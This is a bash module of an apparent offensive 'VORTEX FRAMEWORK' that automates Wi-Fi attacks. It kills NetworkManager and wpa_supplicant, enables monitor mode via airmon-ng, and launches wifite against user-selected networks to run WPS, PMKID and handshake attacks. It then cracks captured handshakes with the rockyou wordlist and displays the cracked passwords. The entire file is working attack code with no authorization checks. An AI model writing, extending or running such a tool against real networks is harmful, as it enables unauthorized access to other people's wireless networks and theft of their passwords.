#!/bin/bash
# =============================================================================
#  VORTEX FRAMEWORK — Module 2: Wifite Target Acquisition Driver
#
#  Proper monitor mode lifecycle:
#    1. Kill interfering processes (NM, wpa_supplicant, etc.)
#    2. Explicitly start monitor mode via airmon-ng → get monitor iface name
#    3. Run wifite on the monitor interface
#    4. Teardown is handled by network_mgr.sh (always runs, even on crash)
#
#  Exported globals:
#    MONITOR_IFACE    — monitor interface created (e.g. wlan0mon)
#    WIFITE_EXIT_CODE — exit code of the wifite process
# =============================================================================

MONITOR_IFACE=""
WIFITE_EXIT_CODE=0

# -----------------------------------------------------------------------------
# preflight_kill
# Kills every process that holds the wireless card and prevents monitor mode.
# This is the primary reason wifite finds 0 targets.
# -----------------------------------------------------------------------------
preflight_kill() {
    echo -e "\e[33m[*] Killing processes that block monitor mode...\e[0m"

    # The canonical tool for this
    airmon-ng check kill 2>/dev/null

    # Belt-and-suspenders kill by name
    for proc in wpa_supplicant dhclient dhcpcd hostapd; do
        pkill -x "$proc" 2>/dev/null && echo -e "\e[33m    killed: $proc\e[0m"
    done

    # Stop (not kill) NetworkManager so it can be restarted cleanly later
    systemctl stop NetworkManager 2>/dev/null
    echo -e "\e[33m    stopped: NetworkManager\e[0m"

    sleep 1
    echo -e "\e[32m[+] Interface cleared.\e[0m"
}

# -----------------------------------------------------------------------------
# setup_monitor_mode <iface>
# Explicitly puts the interface into monitor mode using airmon-ng.
# Populates global MONITOR_IFACE with the created monitor interface name.
# Returns 0 on success, 1 on failure.
# -----------------------------------------------------------------------------
setup_monitor_mode() {
    local iface="$1"

    echo -e "\e[34m[*] Starting monitor mode on: \e[36m$iface\e[0m"

    # Bring interface up first
    ip link set "$iface" up 2>/dev/null

    # Start monitor mode
    local airmon_out
    airmon_out=$(airmon-ng start "$iface" 2>&1)
    echo "$airmon_out" | grep -iE "monitor mode|enabled on" | head -5

    # Detect the monitor interface name (usually wlan0mon, wlx...mon, or mon0)
    # airmon-ng prints: "monitor mode vif enabled on [phy0]wlan0mon" or "enabled for [phy0]wlan0 on [phy0]wlan0mon"
    MONITOR_IFACE=$(echo "$airmon_out" \
        | grep -oP '(?<=enabled (?:on|for) )(?:\[phy\d+\])?[a-zA-Z0-9_-]+mon\d*' \
        | sed -E 's/^\[phy[0-9]+\]//' \
        | head -n 1)

    if [ -z "$MONITOR_IFACE" ]; then
        MONITOR_IFACE=$(echo "$airmon_out" \
            | grep -oP '[a-zA-Z0-9_-]+mon[0-9]*' \
            | head -n 1)
    fi

    # Fallback: check iw dev for any *mon* interface
    if [ -z "$MONITOR_IFACE" ]; then
        MONITOR_IFACE=$(iw dev 2>/dev/null \
            | awk '$1=="Interface" && $2~/mon/{print $2}' \
            | head -n 1)
    fi

    # Second fallback: wlan0mon convention
    if [ -z "$MONITOR_IFACE" ]; then
        local guessed="${iface}mon"
        if ip link show "$guessed" &>/dev/null; then
            MONITOR_IFACE="$guessed"
        fi
    fi

    # Third fallback: in-place monitor mode on original interface name
    if [ -z "$MONITOR_IFACE" ] && iw dev "$iface" info 2>/dev/null | grep -qi "type monitor"; then
        MONITOR_IFACE="$iface"
    fi

    if [ -z "$MONITOR_IFACE" ]; then
        echo -e "\e[31m[-] airmon-ng did not create a monitor interface.\e[0m"
        echo -e "\e[33m[*] Full airmon-ng output:\e[0m"
        echo "$airmon_out"
        return 1
    fi

    echo -e "\e[32m[+] Monitor interface ready: \e[36m$MONITOR_IFACE\e[0m"
    return 0
}

# -----------------------------------------------------------------------------
# execute_wifite_phase <original_iface> <hs_dir> <run_log>
# Full Stage 2 pipeline:
#   1. preflight_kill → clear blockers
#   2. setup_monitor_mode → put card in monitor mode
#   3. run wifite on the monitor interface (native TTY, no wrappers)
# -----------------------------------------------------------------------------
execute_wifite_phase() {
    local iface="$1"
    local hs_dir="$2"
    local run_log="$3"

    local wordlist="${WORDLIST:-/usr/share/wordlists/rockyou.txt}"
    local workspace
    workspace="$(dirname "$hs_dir")"

    mkdir -p "$hs_dir" "$(dirname "$run_log")"

    # Handle compressed rockyou
    if [ ! -f "$wordlist" ] && [ -f "${wordlist}.gz" ]; then
        echo -e "\e[33m[*] Decompressing rockyou.txt.gz — this takes a moment...\e[0m"
        if ! gunzip -k "${wordlist}.gz" 2>/dev/null; then
            gunzip -c "${wordlist}.gz" > "/tmp/rockyou.txt" 2>/dev/null && wordlist="/tmp/rockyou.txt"
        fi
    elif [ ! -f "$wordlist" ] && [ -f "/tmp/rockyou.txt" ]; then
        wordlist="/tmp/rockyou.txt"
    fi

    echo ""
    echo -e "\e[35m  ╔══════════════════════════════════════════════╗\e[0m"
    echo -e "\e[35m  ║       STAGE 2 — WIRELESS ACQUISITION         ║\e[0m"
    echo -e "\e[35m  ╚══════════════════════════════════════════════╝\e[0m"
    echo ""

    # Step 1: Kill blockers
    preflight_kill
    echo ""

    # Step 2: Monitor mode
    if ! setup_monitor_mode "$iface"; then
        echo -e "\e[31m[-] Cannot start monitor mode. Check your driver supports it:\e[0m"
        echo -e "\e[33m    Run: iw phy phy0 info | grep -A 10 'Supported interface modes'\e[0m"
        return 1
    fi
    echo ""

    # Step 3: Launch wifite on the monitor interface
    echo -e "\e[35m  ┌──────────────────────────────────────────────┐\e[0m"
    echo -e "\e[35m  │  Wifite is starting. It will:                 │\e[0m"
    echo -e "\e[35m  │  • Scan all channels for networks             │\e[0m"
    echo -e "\e[35m  │  • List them — press Ctrl+C to stop scanning  │\e[0m"
    echo -e "\e[35m  │  • Ask you to select a target by number       │\e[0m"
    echo -e "\e[35m  │  • Run WPS / PMKID / Handshake attacks        │\e[0m"
    echo -e "\e[35m  │  • Crack password with the wordlist            │\e[0m"
    echo -e "\e[35m  └──────────────────────────────────────────────┘\e[0m"
    echo ""
    echo -e "  Monitor interface : \e[36m$MONITOR_IFACE\e[0m"
    echo -e "  Handshake dir     : \e[36m$hs_dir\e[0m"
    [ -f "$wordlist" ] && echo -e "  Wordlist          : \e[36m$wordlist\e[0m" \
                       || echo -e "  Wordlist          : \e[33m(not found — cracking skipped)\e[0m"
    echo ""

    # Build wifite command
    local wifite_args=(-i "$MONITOR_IFACE" --hs-dir "$hs_dir")
    [ -f "$wordlist" ] && wifite_args+=(--dict "$wordlist")

    local timeout_sec="${WIFITE_TIMEOUT:-0}"
    local run_prefix=()
    if [[ "$timeout_sec" =~ ^[0-9]+$ ]] && [ "$timeout_sec" -gt 0 ]; then
        run_prefix=(timeout "$timeout_sec")
    fi

    # Run from workspace so cracked.txt lands there; log terminal stream if `script` is available
    if command -v script &>/dev/null; then
        local quoted_cmd
        quoted_cmd=$(printf '%q ' "${run_prefix[@]}" wifite "${wifite_args[@]}")
        (cd "$workspace" && script -qefc "$quoted_cmd" "$run_log")
    else
        (cd "$workspace" && "${run_prefix[@]}" wifite "${wifite_args[@]}")
    fi
    WIFITE_EXIT_CODE=$?

    echo ""
    if [ "$WIFITE_EXIT_CODE" -eq 0 ]; then
        echo -e "\e[32m[+] Wifite session ended cleanly.\e[0m"
    else
        echo -e "\e[33m[!] Wifite exited with code $WIFITE_EXIT_CODE.\e[0m"
    fi

    # Show cracked.txt if available
    local cracked_file="${workspace}/cracked.txt"
    export CRACKED_FILE="$cracked_file"
    if [ -f "$cracked_file" ] && [ "$(wc -l < "$cracked_file")" -gt 1 ]; then
        echo -e "\n\e[32m[+] Cracked results:\e[0m"
        column -t -s',' "$cracked_file" 2>/dev/null || cat "$cracked_file"
    fi

    return "$WIFITE_EXIT_CODE"
}
